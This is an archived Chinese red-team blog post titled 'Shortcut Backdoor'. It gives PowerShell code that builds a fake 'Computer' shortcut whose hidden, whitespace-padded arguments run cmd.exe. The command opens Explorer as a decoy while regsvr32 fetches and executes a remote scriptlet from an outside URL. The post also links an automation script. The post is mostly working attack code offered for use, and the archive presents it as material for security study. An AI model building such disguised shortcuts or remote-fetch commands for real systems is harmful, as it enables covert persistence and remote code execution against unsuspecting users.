---
title: Shortcut Backdoor
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/Shortcut_Backdoor.html
published_at: '2016-12-30'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Red Team
- Hack
- 半吊子程序猿
- web
summary: PS code:12345678$file = Get-Content "C:\Users\evi1cg\Desktop\backdoor\link\test.txt"$WshShell = New-Object -comObject
  WScript.Shell$Shortcut = $WshShell.CreateS...
license: 版权归原作者所有
content_hash: sha256:a31ce3e6e9199b27d9ebbea261a6819b2762c5466451e013e947ecf09b9c23b9
---

> **原文标题**：Shortcut Backdoor
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/Shortcut_Backdoor.html>
> **发布日期**：2016-12-30 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

PS code:

```stylus
$file = Get-Content "C:\Users\evi1cg\Desktop\backdoor\link\test.txt"
$WshShell = New-Object -comObject WScript.Shell
$Shortcut = $WshShell.CreateShortcut("C:\Users\evi1cg\Desktop\backdoor\link\计算机.lnk")
$Shortcut.TargetPath = "%SystemRoot%\system32\cmd.exe"
$Shortcut.WindowStyle = 7
$Shortcut.IconLocation = "%SystemRoot%\System32\Shell32.dll,15"
$Shortcut.Arguments = '                                                                                                                                                                                                                                      '+ $file
$Shortcut.Save()
```

test.txt:

```jboss-cli
/c explorer.exe /e,::{20D04FE0-3AEA-1069-A2D8-08002B30309D} | regsvr32.exe /u /s /i:https://evi1cg.github.io/scripts/calc.png scrobj.dll
```

DEMO:

![1.gif](./images/01.gif)

写了一个自动化的脚本，地址如下：

<https://gist.github.com/Ridter/a360f94d8ac9a8c30227e3812dfbb329>

DEMO：

![LNKBDdemo.gif](./images/02.webp)
